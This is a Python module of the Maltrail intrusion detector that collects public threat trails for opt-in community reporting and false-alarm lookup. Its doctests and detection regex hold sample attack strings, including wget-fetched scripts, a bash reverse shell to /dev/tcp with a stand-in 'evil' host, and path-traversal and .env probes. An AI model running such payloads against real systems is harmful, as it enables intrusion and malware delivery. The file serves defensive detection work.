#!/usr/bin/env python3
# coding: utf-8
"""
Copyright (c) 2014-present Maltrail developers (https://github.com/stamparm/maltrail/)
See the file 'LICENSE' for copying permission

The Maltrail community: once a day, a server whose admin said yes (ENABLE_COMMUNITY) reports which PUBLIC trails
were hit the day before and what it runs on, and is told how many other networks saw the same ones. It also learns which trails
are known false alarms: those are not alerted on any more, and the dashboard says so.

What may leave is decided in one place, report(): a trail goes in only when the list of trails has it from
Maltrail's own public trails or from a public feed (PUBLIC). What is not on a list but looks bad goes in through
Finds, unless ENABLE_COMMUNITY_FINDS is off. Own trails, local addresses, sensors and times of day are never in it.
The dashboard and 'maltrail community' show the very same report that is sent.
"""

import collections
import csv
import gzip
import ipaddress
import json
import os
import platform
import re
import sys
import threading
import time
import traceback
import urllib.parse

from core import channels
from core import common
from core import detection
from core import log
from core import release
from core import triage
from core import verdict
from core.alert import parse_event_line
from core.alert import threat_uid
from core.log import log_error
from core.logfmt import events_in
from core.settings import config
from core.settings import CPU_CORES
from core.settings import UNICODE_ENCODING
from core.settings import NAME
from core.settings import VERSION

DEFAULT_URL = "https://community.sekuripy.hr/maltrail"
STATE_FILE = "community.json"
TOLD_FILE = "community_reports.json"            # what was reported by hand, and what came of it
CHECK_PERIOD = 60           # seconds
RETRY_PERIOD = 3600         # after a failed report
SPREAD = 6 * 3600           # the reports of a day arrive over this many hours after midnight, not all at once
MAX_TRAILS = 5000           # per report, the busiest first. These three are what community/server.py takes
MAX_TRAIL = 512
MAX_REPORT = 1500000
MAX_NAME = 200
MAX_NAMES = 10              # of one trail, the busiest
LEAVE_PERIOD = 7 * 86400    # for so long it is tried to tell the server that this one has left
FALSE_ALARMS_PERIOD = 1800  # how often they are asked for
RETIRED = "no longer on Maltrail's list"        # the reason community/server.py gives for what was taken off it, compared word for word
MAX_FALSE_ALARMS = 5000     # of a longer list the first ones
MAX_REPLY = 3 * 1024 * 1024 # bytes. A server gone bad must not take this one along
MAX_NESTED = 40000          # objects and lists in it
MAX_FOLLOWED = 50000        # trails of a day kept in memory while its log is read
MAX_DEVICES = 1000
MAX_SENSORS = 1000          # the busiest, whose devices are told apart
MAX_NOTE = 500
MAX_TOLD = 100              # reports by hand that are remembered, the latest
MAX_TOLD_DAY = 30           # as many as community/server.py takes
TOLD_PERIOD = 6 * 3600      # how often it is asked what came of them
TOLD_KEEP = 60 * 86400
ANSWERS = frozenset(("gone", "false", "real", "add", "fine"))      # the last word on a report by hand. Anything else can still change

# The references of trails anybody can download: Maltrail's own (static) and those of feeds/ (tests/test_community.py
# compares). Not read from feeds/, where an admin may have put a feed of his own.
PUBLIC = frozenset(("static", "abuse.ch", "abuseipdb.com", "binarydefense.com", "blocklist.de", "botscout.com", "cinsscore.com", "dataplane.org", "dshield.org",
                    "emergingthreats.net", "gpf-comics.com", "greensnow.co", "ip.blackhole.monster", "ipnoise.sekuripy.hr", "malwaredomains.com", "myip.ms", "openphish.com",
                    "rulez.sk", "rutgers.edu", "socks-proxy.net", "sslproxies.org", "torproject.org", "turris.cz", "viriback.com"))

BAD_REPLY = (ValueError, TypeError, KeyError, AttributeError, OverflowError, RecursionError)

_lock = threading.Lock()        # the state file
_failed = {"at": 0, "why": None}
_asked = {"at": 0}              # for false alarms
_followed = {"at": 0}           # for what came of reports by hand
_wake = threading.Event()


# An attack that carries a command says where the malware is fetched from: "wget http:/5.6.7.8:43963/x.sh" (the log has one slash)
_FETCHED_RE = re.compile(r"\b(?:wget|curl|fetch|tftp|ftpget|lwp-download)\s[^;|&]{0,200}?(?:(?:https?|t?ftp):/{1,2}|\s)([\w-]{1,63}(?:\.[\w-]{1,63}){1,8}(?::\d{1,5})?)(?=[/\s'\"|;&)]|\Z)|/dev/tcp/(\d{1,3}(?:\.\d{1,3}){3})/(\d{1,5})", re.I)
_ATTACK_RE = re.compile(r"potential (?:remote code execution|directory traversal|web scanning|[\w ]+ injection)|config file access")
_SENT_HEURISTICS = {"potential periodic beaconing": "beacon", "potential iot-malware download": "download", "direct .exe download": "download", "direct .dll download": "download", "direct .scr download": "download", "potential dga domains": "generated", "potential dns tunneling": "tunnel"}
_INFECTED_RE = re.compile(r"potential (?:malware )?infection")
_MORE_RE = re.compile(r" \(\+\d+ more\)\Z")
_INTERNAL_RE = re.compile(r"\.(?:local|lan|corp|home|internal|intranet|private|localdomain|arpa|test|invalid|localhost)\Z")


_LED_RE = re.compile(r"[\da-f.:]+ \(((?:[\w-]+\.)+[a-z][\w-]+)\)\Z", re.I)       # 1.2.3.4 (www.example.com), core/listing.py:_event


def fetched_from(trail):
    """{server: what is fetched from it} for the servers an attack gets its malware from

    >>> sorted(fetched_from("192.168.0.2(/index.php?x=shell_exec&y='wget%20http:/5.6.7.8:43963/x.sh%20-o%20/tmp/k;%20chmod') (HTTP 400)"))
    ['5.6.7.8:43963']
    >>> sorted(fetched_from("(/x?a=busybox+wget+-q+http:/net.evil.cc/a||bash -i >& /dev/tcp/5.6.7.9/4444)")), sorted(fetched_from("curl/8.1 (+http:/help.example)")), sorted(fetched_from("wget http://10.0.0.1/a"))
    (['5.6.7.9:4444', 'net.evil.cc'], [], [])
    >>> fetched_from("(/x?a=wget%20http:/5.6.7.8/bins/x86?id=1%20-o%20a;curl%20http:/5.6.7.9:81/)")
    {'5.6.7.8': '5.6.7.8/bins/x86', '5.6.7.9:81': ''}
    """

    text = trail.replace("+", " ")
    for _ in range(2):          # wget%2520http
        text = urllib.parse.unquote(text)
    retval = {}
    for match in _FETCHED_RE.finditer(text):
        server = (match.group(1) or "%s:%s" % match.group(2, 3)).lower()
        if _is_outside(server) and not retval.get(server):
            path = re.match(r"/[\w./~-]{1,100}(?=[?\s'\"|;&)]|\Z)", text[match.end():], re.A) if match.group(1) else None        # never what follows a "?"
            retval[server] = server + path.group(0) if path else ""
    return retval


def _is_outside(host, cdn=False):
    """A public address or name, with or without a port. `cdn`: also an address many names share"""

    host = host.rpartition(":")[0] or host if host.count(":") == 1 else host
    try:
        return ipaddress.ip_address(host).is_global and (cdn or not common.cdn_ip(host))
    except ValueError:
        return bool(re.match(r"(?=.{4,200}\Z)(?:[\w-]{1,63}\.)+[a-z][a-z-]{1,62}\Z", host, re.I)) and not _INTERNAL_RE.search(host.lower())


def whole(trail, norm):
    """What was really contacted, None when the trail of the list says it all

    >>> whole("(mirror.waft).cc (HTTP 200)", "cc"), whole("evil.example (NXDOMAIN)", "evil.example"), whole("(*).cc", "cc")
    ('mirror.waft.cc', None, None)
    >>> whole("1.2.3.4:443 (connected, asked for pubsub.plex.tv)", "1.2.3.4:443"), whole("evil.example(/a?user=me)", "evil.example")
    ('pubsub.plex.tv', 'evil.example/a')
    >>> whole("1.2.3.4 (cc.taken-over.com)", "1.2.3.4"), whole("1.2.3.4 (NXDOMAIN)", "1.2.3.4")
    ('cc.taken-over.com', None)
    """

    asked = verdict._ASKED_RE.search(trail) or _LED_RE.match(trail)
    name = (asked.group(1) if asked else verdict.full_name(trail)).partition("?")[0]        # what follows may be a password
    return name if name and name != norm and "*" not in name and " " not in name and len(name) <= MAX_NAME else None


class Finds(object):
    """What is NOT on the list, or not as such: the names under .cc, the servers attackers fetch their malware from, who tries
    to break in, and what heuristics noticed of traffic to the outside. One network cannot tell what is new malware. Many can."""

    def __init__(self):
        self.found = {}             # (how, what) -> entry
        self.infected = {}          # device -> malware it contacted
        self.suspects = set()       # devices that the sensor says look infected

    def note(self, how, what, line, info="", trail="", device=None, source=None):
        if (how, what) not in self.found and len(self.found) >= MAX_FOLLOWED:
            return
        entry = self.found.setdefault((how, what), {"events": 0, "infos": set(), "trail": trail, "devices": set(), "sources": set()})
        entry["events"] += events_in(line)
        for name, value in (("infos", info), ("devices", device), ("sources", source)):
            if value and len(entry[name]) < MAX_DEVICES:
                entry[name].add(value)

    def add(self, event, threat, line):
        info, outside, listed = _MORE_RE.sub("", event["info"]), verdict.from_outside(threat), "heuristic" not in event["reference"]
        if not listed and info.startswith("sinkholed by "):         # the answer of a resolver, so the device is where it went. Researchers took the name from a malware
            name = verdict.full_name(event["trail"]).lower()
            if _is_outside(name) and "*" not in name:
                self.note("sinkhole", name, line, info, device=threat.dst)
            return
        if outside:                 # the trail has the name of this network in it, so it is not sent
            for server, url in fetched_from(event["trail"]).items():
                self.note("server", server, line, url, source=threat.src)
            if not listed and _ATTACK_RE.search(info) and _is_outside(threat.src):
                self.note("attack", threat.src, line, info)
        elif listed:
            name = whole(event["trail"], threat.norm)
            own = "/" in (name or "") and not all(_is_outside(_, cdn=True) for _ in [name.partition("/")[0]] + event["dst_ip"].split(","))
            if name and not own:        # a page on a server of this network is nobody's business
                if info.startswith("sinkhole ") and "/" not in name:        # the name is the find, the address is only where it was sent
                    self.note("sinkhole", name, line, info, device=threat.src)
                else:
                    self.note("name", name, line, info, threat.norm, threat.src)
            if info.endswith("(malware)") and len(self.infected) < MAX_DEVICES and not verdict._is_resolver(threat):
                self.infected.setdefault(threat.src, set()).add(threat.norm)
        elif _INFECTED_RE.search(info):     # its trail is the device itself, and that is not sent
            if len(self.suspects) < MAX_DEVICES:
                self.suspects.add(event["src_ip"])
        else:
            how = next((_SENT_HEURISTICS[_] for _ in _SENT_HEURISTICS if _ in info), None)
            if how:
                note = re.search(r":\d+ \(([\w.-]+\.[a-z][\w-]+)\)", event["trail"])        # 1.2.3.4:443 (www.example.com)
                what = note.group(1) if note else re.split(r"[ /(]", verdict.full_name(event["trail"]))[0]
                if how == "tunnel":         # (what is smuggled out).zone, and only the zone may be told
                    what = event["trail"].rpartition(").")[2]
                if _is_outside(what) and "*" not in what:
                    self.note(how, what.lower(), line, info, device=threat.src)

    def sent(self, public):
        """The busiest of each kind"""

        retval, per_trail = [], collections.Counter()
        for how, most in (("server", 100), ("sinkhole", 100), ("name", 200), ("beacon", 50), ("download", 50), ("tunnel", 50), ("generated", 100), ("attack", 300)):
            for (kind, what), entry in sorted((_ for _ in self.found.items() if _[0][0] == how), key=lambda _: (-len(_[1]["sources"]), -_[1]["events"], _[0])):
                trail = entry["trail"]
                if not most or trail and (trail not in public or per_trail[trail] >= MAX_NAMES):
                    continue
                most -= 1
                per_trail[trail] += bool(trail)
                # what else was on the devices that contacted it: next to known malware it is no coincidence
                beside = sorted(set(_ for device in entry["devices"] for _ in self.infected.get(device, ()) if _ in public and _ != trail))[:3]
                infos = sorted(entry["infos"])[:3]
                while len(", ".join(infos)) > 120:      # whole ones: half an address is another one
                    infos.pop()
                retval.append({"how": kind, "what": what, "trail": trail, "info": ", ".join(infos), "infected": len(entry["devices"] & self.suspects), "events": entry["events"], "devices": len(entry["devices"]), "sources": len(entry["sources"]), "beside": beside})
        return retval


def _path():
    return os.path.join(config.LOG_DIR, STATE_FILE)


def state():
    """{"id": ..., "date": last day reported, "at": when, "networks": how many take part, "seen": {trail: other networks},
    "false_alarms": {trail: why}, "confirmed": {trail: why}, "tag": of these two lists,
    "helped": {"false": how many false alarms its reports helped to correct, "add": how many trails came from them, "real": ...}}

    Another version may have written it. What has another form here is as good as missing, what is unknown stays in the file."""

    retval = _load(_path())
    for name, good in (("id", lambda _: re.match(r"[0-9a-f]{32}\Z", _)), ("date", lambda _: re.match(r"\d{4}-\d\d-\d\d\Z", _)), ("tag", lambda _: isinstance(_, str)), ("at", _is_time), ("networks", _is_count),
                       ("seen", lambda _: isinstance(_, dict)), ("false_alarms", lambda _: isinstance(_, dict)), ("confirmed", lambda _: isinstance(_, dict)), ("helped", lambda _: isinstance(_, dict))):
        try:
            if name in retval and not good(retval[name]):
                del retval[name]
        except TypeError:
            del retval[name]
    if "seen" in retval:
        retval["seen"] = dict(_ for _ in retval["seen"].items() if _is_count(_[1]))
    if "helped" in retval:
        retval["helped"] = _counts(retval["helped"])
    for name in ("false_alarms", "confirmed"):
        if name in retval:
            retval[name] = dict((trail, why if isinstance(why, str) else "") for trail, why in retval[name].items())
    return retval


def _is_count(value):
    return isinstance(value, int) and not isinstance(value, bool) and 0 <= value <= 10 ** 12


def _counts(value):
    return dict(_ for _ in value.items() if _is_count(_[1])) if isinstance(value, dict) else {}


def _is_time(value):
    return isinstance(value, (int, float)) and not isinstance(value, bool) and 0 <= value < 10 ** 10


def _load(path):
    try:
        with open(path, encoding="utf8") as f:
            retval = json.load(f)
        return retval if isinstance(retval, dict) else {}
    except (IOError, OSError, ValueError, RecursionError):
        return {}


def _save(content):
    with open(_path() + ".tmp", "w", encoding="utf8") as f:
        json.dump(content, f)
    os.replace(_path() + ".tmp", _path())


def _is_public(reference):
    """
    >>> _is_public("abuseipdb.com (+blocklist.de,dshield.org)"), _is_public("(custom)"), _is_public("(remote custom)"), _is_public("")
    (True, False, False, False)
    """

    names = [_ for _ in re.split(r"[\s(+,)]+", reference) if _]
    if "static" in names and (config.UPDATE_SERVER or config.STATIC_TRAILS_URL != _static_default()):
        return False        # somebody's own list has the same label
    return bool(names) and PUBLIC.issuperset(names)


def _static_default():
    from core import options
    return options.get("STATIC_TRAILS_URL").default


def _public_among(wanted):
    """{trail: "static" or the name of its feed} for those of these trails that are public."""

    retval = {}
    try:
        with open(config.TRAILS_FILE, encoding=UNICODE_ENCODING, errors="replace", newline="") as f:
            for line in f:
                # splitting off the first field is ten times faster than csv, for millions of lines
                if line.split(",", 1)[0].strip('"') in wanted:
                    for row in csv.reader([line]):
                        if len(row) >= 3 and _is_public(row[2]):
                            retval[row[0]] = re.split(r"[\s(+,)]+", row[2].strip("( "))[0]
    except (IOError, OSError):
        pass
    return retval


def _read(path):
    try:
        with open(path, encoding="utf8", errors="replace") as f:
            return f.read(65536)
    except (IOError, OSError):
        return ""


def setup():
    """What this Maltrail runs on and how well it keeps up. For the survey that everybody can read on the community's page."""

    known = dict(re.findall(r'(?m)^(ID|VERSION_ID)="?([^"\n]*)', _read("/etc/os-release")))
    system = "%s %s" % (known["ID"], known.get("VERSION_ID", "")) if known.get("ID") else "%s %s" % (platform.system(), platform.release().split("-")[0])
    model = _read("/proc/device-tree/model").strip("\0 \n")
    pages = os.sysconf("SC_PHYS_PAGES") * os.sysconf("SC_PAGE_SIZE") if "SC_PHYS_PAGES" in getattr(os, "sysconf_names", {}) else 0
    now = time.time()
    sensors = [_ for _ in log.sensor_status() if not log.sensor_stale(_, now)]
    here = [_ for _ in sensors if _.get("address") == "local" and (_.get("uptime") or 0) >= 600]       # the hardware is that of this machine only
    captured, dropped = sum(_.get("captured") or 0 for _ in here), sum(_.get("dropped") or 0 for _ in here)
    return {"os": system.strip().lower()[:40], "arch": platform.machine().lower()[:20], "python": "%d.%d" % sys.version_info[:2],
            "container": os.path.exists("/.dockerenv") or os.path.exists("/run/.containerenv"),
            "machine": re.sub(r" (Model|Rev) .*|[^\w .+-]", "", model)[:40] if model else "virtual" if " hypervisor" in _read("/proc/cpuinfo") else "physical",
            "cores": CPU_CORES, "memory": int(round(pages / float(1 << 30))) or 1 if pages > 0 else None,
            "sensors": len(sensors), "remote_sensors": sum(_.get("address") != "local" for _ in sensors),
            "packets": int(sum((_.get("captured") or 0) / float(_["uptime"]) for _ in here)) if here else None, "lost": round(100.0 * dropped / (captured + dropped), 3) if captured else None,
            "devices": sorted((_["devices"] for _ in sensors if _.get("devices")), reverse=True)[:MAX_SENSORS] or None,      # what each sees in a day
            "alerts": sorted(set(_["kind"] for _ in channels.active()))}


def report(date):
    """What is sent about one day, without the id that goes with it."""

    day, found, marked, finds = verdict.Day(families=False), {}, triage.false_positives(), Finds() if config.ENABLE_COMMUNITY_FINDS is not False else None
    try:
        with open(os.path.join(config.LOG_DIR, "%s.log" % date), "rb") as f:
            for line in f:
                event = parse_event_line(line.decode(UNICODE_ENCODING, "replace"))
                threat = day.add(event) if event and detection.NAME not in event["trail"] and "custom" not in event["reference"] else None
                if threat is not None and finds:
                    finds.add(event, threat, line)
                if "heuristic" in (event or {}).get("reference", ""):
                    continue
                if threat is None or threat.norm not in found and len(found) >= MAX_FOLLOWED:
                    continue
                entry = found.setdefault(threat.norm, {"type": threat.type, "events": 0, "devices": set(), "threats": {}, "false_alarm": False})
                entry["events"] += events_in(line)
                if len(entry["devices"]) < MAX_DEVICES:
                    entry["devices"].add(threat.dst if verdict.from_outside(threat) else threat.src)
                if marked and not entry["false_alarm"] and threat.key not in entry["threats"]:
                    entry["false_alarm"] = threat_uid(event) in marked
                if len(entry["threats"]) < MAX_DEVICES:
                    entry["threats"][threat.key] = threat
    except (IOError, OSError):
        pass            # a day without an event has no log

    trails, size = [], 0
    public = _public_among(set(found))
    for trail in sorted(public, key=lambda _: (-found[_]["events"], _))[:MAX_TRAILS]:
        entry = found[trail]
        size += len(trail) + 150
        if len(trail) > MAX_TRAIL or size > MAX_REPORT:
            continue
        threats = list(entry["threats"].values())
        landed = [verdict.landed(_) for _ in threats]
        trails.append({"trail": trail, "type": entry["type"], "list": public[trail], "events": entry["events"], "devices": len(entry["devices"]),
                       "inbound": all(verdict.from_outside(_) for _ in threats),
                       "connected": True if True in landed else None if None in landed else False, "false_alarm": entry["false_alarm"]})
    return {"version": release.current(), "date": date, "setup": setup(), "trails": trails, "finds": finds and finds.sent(public)}


def yesterday(now=None):
    # noon, so that a day of 23 or 25 hours does not matter
    today = time.strftime("%Y-%m-%d", time.localtime(now))
    return time.strftime("%Y-%m-%d", time.localtime(time.mktime(time.strptime(today + " 12", "%Y-%m-%d %H")) - 86400))


def _ask(path, content=None, headers=()):
    response = {}
    headers = dict({"User-agent": "%s/%s" % (NAME, VERSION), "Accept-encoding": "gzip"}, **dict(headers))
    if content is not None:
        content = gzip.compress(json.dumps(content).encode("utf8"))
        headers.update({"Content-Type": "application/json", "Content-Encoding": "gzip"})
    text = common.retrieve_content((config.COMMUNITY_URL or DEFAULT_URL).rstrip("/") + path, data=content, headers=headers, response=response, limit=MAX_REPLY, follow=False)
    if text.count("[") + text.count("{") > MAX_NESTED:      # each becomes many times its size in memory
        text = ""
    return text, response


def fetch_false_alarms():
    """Which trails turned out to be false alarms. True when the list is another one than before."""

    present = state()
    tag = present.get("tag") if "confirmed" in present else None        # an older version kept only a part of that answer
    text, response = _ask("/v1/false-alarms", headers={"If-None-Match": tag} if tag else ())
    if response.get("code") == 304:
        return False
    try:
        answer = json.loads(text)
        # the other end may be years newer, or older: what is not understood is left out, not everything with it
        found, confirmed = [dict([(trail, why[:200] if isinstance(why, str) else "") for trail, why in sorted(_.items()) if 0 < len(trail) <= MAX_TRAIL][:MAX_FALSE_ALARMS])
                            for _ in (answer["false_alarms"], answer["confirmed"] if isinstance(answer.get("confirmed"), dict) else {})]
    except BAD_REPLY:
        log_error("the list of false alarms could not be fetched (%s)" % (common.last_retrieve_error or "it is not one"), single=True)
        return False
    with _lock:
        if config.ENABLE_COMMUNITY:
            _save(dict(state(), false_alarms=found, confirmed=confirmed, tag=response["headers"].get("etag")))
    return True


def false_alarms():
    """{trail: why}"""

    return _cached().get("false_alarms") or {} if config.ENABLE_COMMUNITY else {}


def false_alarms_tag():
    """Another one when the list is another one, for whoever keeps an answer that depends on it."""

    return _cached().get("tag") if config.ENABLE_COMMUNITY else None


def is_false_alarm(trail, reference):
    """`trail` as in verdict.Threat.norm. Never one of the user's own trails, and nothing a heuristic found."""

    why = false_alarms().get(trail)
    return why is not None and "custom" not in reference and "heuristic" not in reference and (why != RETIRED or "static" in reference)      # a feed may still have it


def confirmed(trail, reference):
    """Why it is rightly on the list ("" when nobody said), or None when nobody has looked at it."""

    why = _cached().get("confirmed", {}).get(trail) if config.ENABLE_COMMUNITY else None
    return None if "custom" in reference or "heuristic" in reference or is_false_alarm(trail, reference) else why


def is_false_event(fields):
    """The same for the fields of a log line (core/logfmt.py)."""

    return bool(false_alarms()) and is_false_alarm(verdict.normalized(fields[8]), fields[10])


def send(date):
    """Report one day. Returns the new state, raises ValueError with the reason when it did not arrive."""

    with _lock:
        present = state()
        ident = present.get("id") or os.urandom(16).hex()
        if not present.get("id"):
            _save(dict(present, id=ident))        # first: a second one after a lost answer would count as another network
    content = report(date)
    sent = set(_["trail"] for _ in content["trails"])
    text, response = _ask("/v1/report", dict(content, id=ident))
    try:
        answer = json.loads(text)
    except BAD_REPLY:
        answer = None
    if response.get("code") != 200 or not isinstance(answer, dict):
        raise ValueError(common.last_retrieve_error or "HTTP %s, not the answer of a community server" % response.get("code"))
    # It has arrived. The rest is news, and a server years newer may tell it in another way: that is no reason to send it again
    others, few, networks = answer.get("seen"), answer.get("few"), answer.get("networks")
    seen = dict((trail, count) for trail, count in others.items() if trail in sent and _is_count(count)) if isinstance(others, dict) else {}
    seen.update((trail, 0) for trail in (few if isinstance(few, list) else ()) if isinstance(trail, str) and trail in sent and trail not in seen)      # on less than three others: how many is not said
    with _lock:
        present = dict(state(), id=ident, date=date, at=int(time.time()), seen=seen)
        if _is_count(networks):
            present["networks"] = networks
        if isinstance(answer.get("helped"), dict):
            present["helped"] = _counts(answer["helped"])
        if config.ENABLE_COMMUNITY:
            _save(present)
    return present


def seen(trail):
    """{"others": how many other networks reported this trail, 0 for "one or two", "networks": how many take part}, or None"""

    if not config.ENABLE_COMMUNITY:
        return None
    present = _cached()
    others = present.get("seen", {}).get(trail)
    return {"others": others, "networks": present.get("networks")} if others is not None else None


_cache = {"sig": None, "state": {}}


def _cached():
    try:
        info = os.stat(_path())
        sig = (info.st_mtime, info.st_size, info.st_ino)
    except OSError:
        return {}
    if _cache["sig"] != sig:
        _cache.update(state=state(), sig=sig)
    return _cache["state"]


def status():
    """For the Settings page and the command line."""

    present = state()
    return {"answered": config.ENABLE_COMMUNITY is not None, "on": bool(config.ENABLE_COMMUNITY), "date": present.get("date"), "at": present.get("at"), "networks": present.get("networks"),
            "problem": _failed["why"] if config.ENABLE_COMMUNITY else None, "url": config.COMMUNITY_URL or DEFAULT_URL,
            "false_alarms": len(present.get("false_alarms") or {}), "helped": present.get("helped", {})}


def leave():
    """Have the server delete what was reported, then forget the id: whoever joins again is a new network."""

    present = state()
    if present.get("id"):
        _, response = _ask("/v1/leave", {"id": present["id"]})
        if response.get("code") != 200:
            try:
                if time.time() - os.stat(_path()).st_mtime < LEAVE_PERIOD:
                    return False
            except OSError:
                pass
    with _lock:
        if not config.ENABLE_COMMUNITY:
            try:
                os.unlink(_path())
            except OSError:
                pass
    return True


def step(now=None):
    """One look at whether there is something to do. Returns True when a report was sent."""

    now = time.time() if now is None else now
    if not 0 <= now - _followed["at"] < TOLD_PERIOD:
        _followed["at"] = now
        follow(now)
    if not config.ENABLE_COMMUNITY:
        if os.path.exists(_path()) and not 0 <= now - _failed["at"] < RETRY_PERIOD:
            _failed.update(at=0 if leave() else now, why=None)
        return False
    if not 0 <= now - _asked["at"] < FALSE_ALARMS_PERIOD:
        _asked["at"] = now
        fetch_false_alarms()
    present, date = state(), yesterday(now)
    if date <= present.get("date", "") <= time.strftime("%Y-%m-%d", time.localtime(now)) or now - _failed["at"] < RETRY_PERIOD and now >= _failed["at"]:
        return False
    if present.get("date") and present.get("id"):         # the first one goes at once, so that one sees that it works
        clock = time.localtime(now)
        if clock.tm_hour * 3600 + clock.tm_min * 60 < int(present["id"][:8], 16) % SPREAD:
            return False
    try:
        send(date)
    except (ValueError, IOError, OSError) as ex:
        _failed.update(at=now, why="%s" % ex)
        log_error("the community report could not be sent (%s)" % ex, single=True)
        return False
    _failed.update(at=0, why=None)
    return True


# ---- reports by hand: somebody says that a trail is wrong, or wants it looked at. Also without taking part ----

def subject(event):
    """What a report about this event is about: the entry of the public list, or for a heuristic whatever public name
    or address it found. Raises ValueError with the reason when there is nothing to report.

    >>> subject({"trail": "(cdn).evil.example (NXDOMAIN)", "reference": "abuse.ch", "src_ip": "192.168.0.2", "dst_ip": "192.168.0.1"})
    ('evil.example', 'abuse.ch', 'cdn.evil.example')
    >>> subject({"trail": "(btmaq).com", "reference": "(heuristic)", "src_ip": "192.168.0.2", "dst_ip": "192.168.0.1"})
    ('btmaq.com', 'heuristic', '')
    >>> subject({"trail": "www.mine.example.org(/index.php?x=../../etc/passwd)", "reference": "(heuristic)", "src_ip": "5.6.7.8", "dst_ip": "192.168.0.3"})
    ('5.6.7.8', 'heuristic', '')
    >>> subject({"trail": "5.6.7.8:443 (code.example.org) (only this device, since 2026-12-23)", "reference": "(heuristic)"})
    ('5.6.7.8:443', 'heuristic', 'code.example.org')
    >>> [subject({"trail": "www.mine.example.org(/.env)", "reference": "(heuristic)", "src_ip": _, "dst_ip": "192.168.0.3"})[0] for _ in ("172.71.247.142,5.6.7.8", "172.71.247.142,10.0.0.1")]
    ['5.6.7.8', '172.71.247.142']
    """

    trail, reference = event.get("trail") or "", event.get("reference") or ""
    # Somebody from outside: the name and address in the trail are those of the user's own server, and nobody else's business
    source = event.get("src_ip") or ""        # "edge,client" through a CDN: it is about the client, and never about our server
    visitor = next((_ for _ in (verdict._fwd_client(source), source.split(",")[0]) if _is_outside(_, cdn=True)), None)
    norm = verdict.normalized(trail)
    if detection.NAME in trail:
        raise ValueError("this is Maltrail's own test")
    if "heuristic" in reference:
        name = whole(trail, "") or norm
        if re.search("tunnel|exhaustion", event.get("info") or ""):     # what is in front may be the data that is smuggled out
            name = norm = trail.rpartition(").")[2].split(" ")[0]
        for what in (name, norm) if event.get("type") == "DNS" else (visitor,) if visitor else (name, norm, event.get("dst_ip") or ""):       # the other end of DNS is only a resolver
            if _is_outside(what, cdn=True):
                called = re.search(r" \(([\w.-]+)\)", trail) if re.match(r"[\d.]+(:\d+)?\Z", what) else None        # what the device called this address
                return what.lower(), "heuristic", called.group(1).lower() if called and _is_outside(called.group(1), cdn=True) and not re.match(r"[\d.]+\Z", called.group(1)) else ""
        raise ValueError("this is only about your own network, there is nothing in it that others know")
    if not reference and _is_outside(trail, cdn=True):
        return trail, "", ""        # on no list, see about()
    if not _is_public(reference):
        raise ValueError("this trail is on a list of your own, only you can correct it")
    if not norm or norm == "*" or len(norm) > MAX_TRAIL:
        raise ValueError("this is not one trail of a list")
    return norm, re.split(r"[\s(+,)]+", reference.strip("( "))[0], whole(trail, norm) or "" if not visitor else ""


def tip(kind, event, note="", events=0, devices=0):
    """Everything that is sent, for whoever wants to see it first. `kind`: "false" (a false alarm) or "look" (please have a look)"""

    if kind not in ("false", "look"):
        raise ValueError("a report says 'false' or 'look'")
    trail, source, name = subject(event)
    if kind == "false" and not source:
        raise ValueError("it is on none of the lists, so there is nothing to correct")
    return {"kind": kind, "trail": trail, "name": name, "type": event.get("type") or "", "list": source, "info": re.sub(r" \((?:retro|\+\d+ more).*", "", event.get("info") or "")[:120],
            "events": events, "devices": devices, "note": " ".join(note.split())[:MAX_NOTE], "version": release.current()}


def about(name):
    """The event a report about something typed in would have, with what the list of trails says about it."""

    retval = {"trail": name, "type": "IP" if re.match(r"[\d.]+(:\d+)?\Z|[\da-fA-F:]+\Z", name) else "URL" if "/" in name else "DNS"}
    try:
        with open(config.TRAILS_FILE, encoding=UNICODE_ENCODING, errors="replace", newline="") as f:
            for line in f:
                if line.split(",", 1)[0].strip('"') == name:
                    for row in csv.reader([line]):
                        if len(row) >= 3:
                            return dict(retval, info=row[1], reference=row[2])
    except (IOError, OSError):
        pass
    return retval


def _told():
    """{trail: {"answer", "reason", "kind", "list", "at"}}"""

    return dict((trail, dict(_, **_answered(_))) for trail, _ in _load(os.path.join(config.LOG_DIR, TOLD_FILE)).items() if isinstance(_, dict) and _is_time(_.get("at")))


def _keep_told(change):
    with _lock:
        present = _told()
        change(present)
        latest = sorted(present.items(), key=lambda _: -_[1]["at"])[:MAX_TOLD]
        path = os.path.join(config.LOG_DIR, TOLD_FILE)
        with open(path + ".tmp", "w", encoding="utf8") as f:
            json.dump(dict(latest), f)
        os.replace(path + ".tmp", path)


def _answered(answer):
    """What a server says of a report by hand. A word that is not known here is kept: it can be shown"""

    word, reason = answer.get("answer"), answer.get("reason")
    return {"answer": word[:20] if isinstance(word, str) and re.match(r"[\w -]+\Z", word) else "open", "reason": reason[:200] if isinstance(reason, str) and reason.isprintable() else ""}


def tell(content):
    """Send what tip() made. Returns what is remembered of it, raises ValueError with the reason when it did not arrive."""

    now = int(time.time())
    if sum(now - _["at"] < 86400 for _ in _told().values()) >= MAX_TOLD_DAY:
        raise ValueError("%d reports a day are enough, please go on tomorrow" % MAX_TOLD_DAY)
    text, response = _ask("/v1/tell", content)
    try:
        answer = json.loads(text)
    except BAD_REPLY:
        answer = None
    if response.get("code") != 200 or not isinstance(answer, dict):
        raise ValueError({400: "the community server knows no such trail, name or address", 404: "this community server does not take reports by hand", 429: "too many reports for today, please go on tomorrow"}.get(response.get("code"))
                         or common.last_retrieve_error or "HTTP %s, not the answer of a community server" % response.get("code"))
    retval = dict(_answered(answer), kind=content["kind"], list=content["list"], at=now)
    _keep_told(lambda present: present.update({content["trail"]: retval}))
    return retval


def told(event):
    """What was reported about the trail of this event, or None"""

    try:
        return _told().get(subject(event)[0])
    except (ValueError, KeyError):
        return None


def follow(now=None):
    """Ask what came of the reports nobody has looked at yet."""

    now = time.time() if now is None else now
    waiting = [{"trail": trail, "list": _.get("list")} for trail, _ in _told().items() if _["answer"] not in ANSWERS and now - _["at"] < TOLD_KEEP]
    if not waiting:
        return
    try:
        answers = dict((trail, _answered(_)) for trail, _ in json.loads(_ask("/v1/told", {"trails": waiting})[0])["answers"].items() if isinstance(_, dict))
    except BAD_REPLY:
        return                  # next time

    def change(present):
        for trail, answer in answers.items():
            if trail in present:
                present[trail].update(answer)
    if answers:
        _keep_told(change)


def wake():
    """The setting has changed: look now, not in a minute."""

    _failed.update(at=0, why=None)
    _asked["at"] = 0
    _wake.set()


def start():
    def run():
        while True:
            try:
                step()
            except Exception as ex:
                log_error("community: %s: %s" % (type(ex).__name__, ex), single=True)
                if config.SHOW_DEBUG:
                    traceback.print_exc()
